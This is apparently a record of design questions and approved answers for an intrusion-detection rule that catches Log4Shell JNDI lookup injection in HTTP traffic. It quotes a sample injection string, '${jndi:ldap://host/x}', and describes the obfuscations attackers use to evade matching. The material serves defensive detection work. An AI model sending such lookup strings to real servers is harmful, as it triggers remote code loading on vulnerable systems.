## Question

CVE-2021-44228 (Log4Shell) intake: (1) Variant/stage: detect the JNDI lookup injection over HTTP (URI, headers incl. User-Agent, plus body if feasible), incl. common obfuscations (${lower:}, ${::-j}, ${env:..:-}, URL-encoding), ldap/ldaps/rmi/dns schemes? Rule 77 already exists for part of this. (2) Intent ATTACK? (3) Thresholds: none (single-request match)? (4) PR: no, Issue: no?

Answer used: Variant: HTTP request with JNDI lookup in URI / User-Agent / other headers (jndi + ldap/ldaps/rmi/dns scheme, with ${...} nested-lookup obfuscation normalised); intent ATTACK; no thresholds (per-request); PR: no; Issue: no.

## Question

Step 3/4 design for CVE-2021-44228 rule 230 (log4shell_jndi_lookup). Attack: attacker puts a log4j lookup `${jndi:ldap://host/x}` (possibly obfuscated with ${lower:}, ${::-j}, ${env:X:-}) into any request field that the app logs (URI, User-Agent, X-Api-Version, Authorization, ...); vulnerable log4j resolves it and loads remote code. Design: single-packet ATTACK rule, THEN delay 0; event 1 = `#em_log4j_jndi(tcp.p_payload, tcp.payload_len)` (bounded scan; %-decode, strip `${...}` obfuscation by evaluating lookup nesting, lower-case, match `jndi:` + ldap/ldaps/rmi/dns/iiop/http then `:`), event 2 = `(ip.src != ip.dst)` for addresses. DPI feasibility: http.uri/http.user_agent SUPPORTED (probed), but arbitrary headers (X-Api-Version, Authorization) are not extracted (http.header 'not implemented', no http.x_api_version) and the ldap-http-method variants are not even classified as HTTP -> WORKAROUND via tcp.p_payload scan (cost: misses payloads split across TCP segments and TLS; may match non-HTTP carriers, which is desired). Existing rule 77 only covers http.uri/user_agent with fixed strings. Approve design and accept the WORKAROUND (status capped at PARTIAL; DPI request docs/dpi-requests/230.log4shell_jndi_lookup.md written, not filed)?

Answer used: Yes: approve the design and accept the tcp.p_payload WORKAROUND; write the DPI request file but do not file an issue.

